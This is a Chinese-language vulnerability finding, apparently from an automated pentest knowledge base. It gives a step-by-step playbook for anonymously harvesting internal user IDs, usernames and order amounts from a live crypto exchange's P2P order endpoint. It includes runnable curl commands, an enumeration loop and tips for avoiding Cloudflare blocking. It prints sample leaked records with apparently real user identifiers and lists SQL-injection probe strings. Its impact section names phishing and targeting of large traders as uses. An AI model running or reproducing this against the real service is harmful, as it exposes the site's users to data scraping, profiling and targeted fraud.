# bitbns GET /order/getAllUSDTINR/ 零凭据泄露 P2P 挂单者内部 uid + uname + 金额画像

实例：`https://bitbns.com/order/getAllUSDTINR/`（Express + Cloudflare 前置）
来源：task#226 / finding_id=3376（verified / confirmed / medium）

## 1. 前置条件

- **零账号 / 零 Cookie / 零认证头**。
- 目标可达（Cloudflare 前置，正常桌面 UA 即可）。
- `curl -sS --noproxy '*'` 直连（平台 mitm 代理对该站 CONNECT 常 502，走代理是最常见的假阴性来源）。

## 2. 主判据：单发即返回他人挂单

```bash
curl -sS -m 25 --noproxy '*' \
  -H 'Source: app_call' -H 'Accept: application/json' \
  'https://bitbns.com/order/getAllUSDTINR/?market=0'
```

命中（本例 LEN=2514，md5 稳定）：

```json
[{"status":1,"data":"{\"buy\":[{\"ee\":\"145694\",\"amt\":\"500.0000\",\"rate\":\"78.5000\",
  \"isOnline\":\"0\",\"uid\":\"1104816\",\"uname\":\"user1104816\"},
  {\"ee\":\"145691\",\"amt\":\"1996.8900\",\"rate\":\"78.0200\",\"isOnline\":\"0\",
   \"uid\":\"1335443\",\"uname\":\"Fabrav\"}, ... 共 20 条 ]}"}]
```

注意 `data` 是**被转义的 JSON 字符串**，要二次 `json.loads`。

## 3. 横向枚举（本条的价值所在）

`market` 是连续正整数，每个值切到一整套不同的挂单者数据集：

```bash
for m in 0 1 2 3 4 5; do
  curl -sS -m 25 --noproxy '*' -H 'Source: app_call' -H 'Accept: application/json' \
    "https://bitbns.com/order/getAllUSDTINR/?market=$m" -o m$m.json
  python3 -c "
import json,sys
d=json.load(open('m$m.json'))[0]['data']; d=json.loads(d)
rows=d.get('buy',[])+d.get('sell',[])
print('market=$m', 'rows=',len(rows), 'uniq_uid=',len({r['uid'] for r in rows}), 'amt_sum=',round(sum(float(r['amt']) for r in rows),2))"
done
```

实测：`market=0` → 20 条 / 去重 uid 12 / amt 合计 24433.69；
`market=2` → 16 条 / 去重 uid 6 / amt 合计 130500.0（最大单笔 10500.0000），两组 uid **无重叠**。

## 4. 字段与越界判定

暴露字段：`ee`（matchId）、`amt`、`rate`、`isOnline`、`uid`、`uname`。

其中 `uid` 属**越界**：从 bundle（`Xa=e=>L(\`${c}/order${f}/getAllUSDTINR/\`,e)`）反查渲染路径，
前端只用 `amt` / `rate` / `uname` / `isOnline`，并用 `ee` 作为 matchId 回填 —— `uid` 不被任何渲染路径消费，
是服务端多余吐出的**内部数字用户 ID**。

## 5. 不算什么（重要边界）

- **不是 SQLi**：`market=99999||1=1`、`||1=2`、`0'`、`abc` 四发响应**逐字节相同**
  （同 LEN=2514 / 同 md5），响应体 grep `ER_[A-Z_]+|SQL syntax|myquery parameter validation|PDOException|Fatal error` 零命中
  ⇒ market 是白名单整数映射，不进 SQL 表达式。别在这条上继续试注入。
- 不含口令、邮箱、手机号、KYC 文档或余额；泄露的是内部用户标识 + 交易行为（挂单金额/汇率/在线态）。

## 6. 影响

可匿名批量建立「内部 uid ↔ 用户名 ↔ 挂单金额/汇率/在线态」映射表，用于：
定向社工与钓鱼（结合站内其它泄露面）、交易行为画像、attack 面排序（大额挂单者优先）。
`recordsTotal` 未给出，但 market 可连续铺开 ⇒ 覆盖面接近全站挂单者。

## 7. 失败/误判常见原因

| 现象 | 原因 |
|---|---|
| 502 / 000 | 走了本地 mitm 代理（该站 CONNECT 恒 502）；必须 `--noproxy '*'` 或 `requests trust_env=False` |
| 200 但 `data` 解析失败 | `data` 是被转义的 JSON 字符串，需要二次 `json.loads` |
| 403 / Cloudflare 挑战页 | 加桌面 UA；串行 ≥2~3s，不要并发 |
| 返回空 buy/sell | market 值不存在（换成 0/2 等已知值做基线） |
| 想用 market 做注入 | 别试：四发逐字节同形，已证否 |

## 8. 相邻面提醒

同站的 `Source: app_call` 头**不是**任何 KYC/归属闸门的鉴权旁路（三态 A/B 逐字节相同，见 kb 中 bitbns 阴性条目）；
本条只是普通匿名 GET，不依赖该头（带上是为了更像 App 流量）。
另：`/order/*` 的写接口有 CSRF 成对 cookie 校验，与本读接口无关。